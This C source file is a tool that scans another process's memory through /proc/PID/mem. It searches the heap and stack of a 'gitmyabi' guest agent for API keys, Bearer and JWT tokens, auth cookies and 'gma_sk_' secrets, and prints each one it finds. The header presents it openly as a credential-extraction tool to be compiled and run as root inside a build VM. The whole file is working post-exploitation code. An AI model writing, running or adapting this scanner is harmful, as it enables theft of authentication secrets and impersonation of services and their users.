/*
 * gitmyabi-agent-memscan.c
 *
 * /proc/pid/mem heap scanner for gitmyabi-guest-agent HTTP auth credential extraction.
 * Targets: x-api-key pre-shared secret, JWT auth tokens, Bearer tokens.
 *
 * Compile inside build VM:
 *   gcc -O2 -o /tmp/memscan gitmyabi-agent-memscan.c
 *
 * Usage:
 *   /tmp/memscan <PID>
 *
 * Scans all rw-p anonymous segments (Go heap, goroutine stacks, bufio buffers,
 * HTTP/2 HPACK dynamic table) for HTTP Authorization material.
 *
 * Environment: Linux, root required (for /proc/PID/mem cross-process read),
 * gcc, no python3, no socat. Build VM at 172.26.0.x, outbound internet via NAT.
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/types.h>

/* Scan chunk size: 64KB. Keeps memory pressure low for goroutine stack segments. */
#define CHUNK_SZ  65536

/* Bytes of surrounding context printed around each match. */
#define CTX_BYTES 96

/* Patterns to find. All HTTP/2 HPACK field names appear lowercase on wire.
 * Go's net/http2 also stores them lowercased in the HPACK dynamic table.
 * Additionally scan for the gitmyabi user API key prefix (gma_sk_) which may
 * appear in env or config alongside the service key. */
static const char * const PATTERNS[] = {
    "Authorization: Bearer ",   /* HTTP/1.1 bufio buffer, case-exact */
    "Authorization: bearer ",   /* Some Go clients normalise to lowercase */
    "authorization: bearer ",   /* HTTP/2 HPACK field (lowercase on wire) */
    "authorization: ",          /* Catch any authorization header value */
    "x-api-key: ",              /* HTTP/2 HPACK field — primary agent auth */
    "X-Api-Key: ",              /* HTTP/1.1 variant */
    "X-API-Key: ",              /* HTTP/1.1 variant */
    "x-auth-token: ",           /* Alternative token header */
    "Authorization: Token ",    /* Token auth variant */
    "auth_token=",              /* Cookie value in outgoing requests */
    "gma_sk_",                  /* gitmyabi API key prefix — may appear in config/env */
    NULL
};

/*
 * is_jwt_prefix — returns 1 if buf[i..i+2] == "eyJ" (base64url-encoded '{').
 * Requires the byte BEFORE position i to be a plausible token boundary:
 * space, quote, colon, newline, or NUL — to avoid matching inside binary data.
 */
static int is_jwt_prefix(const unsigned char *buf, size_t len, size_t i)
{
    if (i + 3 > len) return 0;
    if (!(buf[i] == 'e' && buf[i+1] == 'y' && buf[i+2] == 'J')) return 0;
    if (i == 0) return 1;
    unsigned char prev = buf[i - 1];
    return (prev == ' ' || prev == '"' || prev == '\'' ||
            prev == ':' || prev == '\n' || prev == '\r' ||
            prev == 0x00 || prev == '\t');
}

/*
 * print_match — prints the match pattern, virtual address, and value
 * (up to 512 printable bytes, stopping at CR/LF/NUL).
 */
static void print_match(const unsigned char *buf, size_t buflen,
                         size_t value_start,          /* first byte after pattern */
                         unsigned long seg_vaddr,     /* base vaddr of this chunk */
                         size_t chunk_offset,         /* offset of chunk start in segment */
                         size_t match_start_in_chunk, /* offset of pattern start in chunk */
                         const char *pattern)
{
    unsigned long vaddr = seg_vaddr + chunk_offset + match_start_in_chunk;

    printf("\n[+] MATCH  pattern  : %s\n", pattern);
    printf("    vaddr           : 0x%lx\n", vaddr);
    printf("    value           : ");

    size_t i;
    for (i = value_start; i < buflen && i < value_start + 512; i++) {
        unsigned char c = buf[i];
        if (c == '\r' || c == '\n' || c == '\0') break;
        if (c >= 0x20 && c < 0x7f)
            putchar(c);
        else
            printf("\\x%02x", (unsigned int)c);
    }
    putchar('\n');

    /* Hex dump of first 48 bytes starting at pattern start (shows raw encoding) */
    printf("    hex[0..47]      : ");
    size_t dump_end = match_start_in_chunk + 48;
    if (dump_end > buflen) dump_end = buflen;
    for (i = match_start_in_chunk; i < dump_end; i++)
        printf("%02x", buf[i]);
    putchar('\n');
}

/*
 * scan_chunk — scans one chunk buffer for all patterns and JWT prefixes.
 * seg_vaddr: virtual base address of the memory segment this chunk belongs to.
 * chunk_offset: byte offset of this chunk from seg_vaddr.
 */
static void scan_chunk(const unsigned char *buf, size_t n,
                        unsigned long seg_vaddr, size_t chunk_offset)
{
    size_t i;

    /* Pattern scan */
    int p;
    for (p = 0; PATTERNS[p] != NULL; p++) {
        size_t plen = strlen(PATTERNS[p]);
        if (plen == 0 || plen > n) continue;
        for (i = 0; i + plen <= n; i++) {
            if (memcmp(buf + i, PATTERNS[p], plen) == 0) {
                print_match(buf, n, i + plen, seg_vaddr, chunk_offset, i, PATTERNS[p]);
                /* Advance past this match to avoid duplicate overlapping hits */
                i += plen - 1;
            }
        }
    }

    /* Standalone JWT scan: "eyJ" not preceded by any pattern keyword above */
    for (i = 0; i + 3 <= n; i++) {
        if (is_jwt_prefix(buf, n, i)) {
            print_match(buf, n, i + 3, seg_vaddr, chunk_offset, i, "JWT[eyJ...]");
            i += 3;
        }
    }
}

/*
 * scan_region — reads [start, end) from /proc/PID/mem via pread() in CHUNK_SZ
 * chunks and passes each to scan_chunk().
 * Skips regions larger than 256MB (not plausible Go heap for a 5.4MB binary).
 */
static void scan_region(int memfd, unsigned long start, unsigned long end,
                         const char *label)
{
    size_t reglen = (size_t)(end - start);
    if (reglen == 0) return;
    if (reglen > 256UL * 1024 * 1024) {
        fprintf(stderr, "    [skip] %s 0x%lx-0x%lx: too large (%zu MB)\n",
                label, start, end, reglen >> 20);
        return;
    }

    unsigned char *chunk = malloc(CHUNK_SZ);
    if (!chunk) {
        fprintf(stderr, "    [oom] could not allocate chunk buffer\n");
        return;
    }

    size_t off;
    for (off = 0; off < reglen; off += CHUNK_SZ) {
        size_t toread = (off + CHUNK_SZ <= reglen) ? CHUNK_SZ : (reglen - off);
        ssize_t n = pread(memfd, chunk, toread, (off_t)(start + off));
        if (n <= 0) continue;  /* Page may be swapped or unreadable; skip */
        scan_chunk(chunk, (size_t)n, start, off);
    }

    free(chunk);
}

int main(int argc, char *argv[])
{
    if (argc < 2) {
        fprintf(stderr, "Usage: %s <PID>\n", argv[0]);
        return 1;
    }

    int target_pid = atoi(argv[1]);
    if (target_pid <= 0) {
        fprintf(stderr, "Invalid PID: %s\n", argv[1]);
        return 1;
    }

    char maps_path[64], mem_path[64];
    snprintf(maps_path, sizeof(maps_path), "/proc/%d/maps", target_pid);
    snprintf(mem_path,  sizeof(mem_path),  "/proc/%d/mem",  target_pid);

    FILE *maps = fopen(maps_path, "r");
    if (!maps) {
        perror("fopen /proc/PID/maps");
        fprintf(stderr, "Are you root? PID %d running?\n", target_pid);
        return 1;
    }

    int memfd = open(mem_path, O_RDONLY);
    if (memfd < 0) {
        perror("open /proc/PID/mem");
        fclose(maps);
        return 1;
    }

    printf("[*] gitmyabi-agent-memscan\n");
    printf("[*] target PID   : %d\n", target_pid);
    printf("[*] maps path    : %s\n", maps_path);
    printf("[*] mem fd       : %d\n", memfd);
    printf("[*] patterns     : x-api-key, Authorization:Bearer, JWT, gma_sk_\n\n");

    char line[512];
    int total_regions = 0;
    int scanned_regions = 0;

    while (fgets(line, sizeof(line), maps)) {
        unsigned long start, end, inode;
        char perms[8], offset_str[20], dev[12];
        char name[256];
        name[0] = '\0';

        int parsed = sscanf(line, "%lx-%lx %7s %19s %11s %lu %255[^\n]",
                            &start, &end, perms, offset_str, dev, &inode, name);
        if (parsed < 6) continue;

        total_regions++;

        /*
         * Target memory regions for Go process:
         *
         * 1. rw-p + inode==0 (anonymous private): Go heap pages, goroutine stacks,
         *    TLS record buffers, bufio.Writer buffers, HPACK dynamic table allocations.
         *    These are the primary locations for HTTP auth headers.
         *
         * 2. rw-p + name=="[heap]": named heap segment (may overlap with anonymous).
         *
         * 3. rw-p + name starts with "[stack": main thread stack.
         *
         * Skip: r--p (read-only rodata/text), r-xp (executable text),
         *        file-backed mappings (shared libs, the agent binary itself —
         *        these are covered separately via /proc/PID/environ + strings).
         */
        int is_rw    = (perms[0] == 'r' && perms[1] == 'w');
        int is_priv  = (perms[3] == 'p');
        int is_anon  = (inode == 0 && (name[0] == '\0' || name[0] == '['));
        int is_heap  = (strstr(name, "[heap]")  != NULL);
        int is_stack = (strstr(name, "[stack") != NULL);

        if (!is_rw || !is_priv) continue;
        if (!is_anon && !is_heap && !is_stack) continue;

        char label[64];
        if (is_heap)       snprintf(label, sizeof(label), "[heap]");
        else if (is_stack) snprintf(label, sizeof(label), "[stack]");
        else               snprintf(label, sizeof(label), "anon@0x%lx", start);

        fprintf(stderr, "  [scan] %s 0x%lx-0x%lx (%zu KB)\n",
                label, start, end, (size_t)(end - start) / 1024);

        scan_region(memfd, start, end, label);
        scanned_regions++;
    }

    printf("\n[*] done. total_regions=%d scanned=%d\n", total_regions, scanned_regions);

    fclose(maps);
    close(memfd);
    return 0;
}
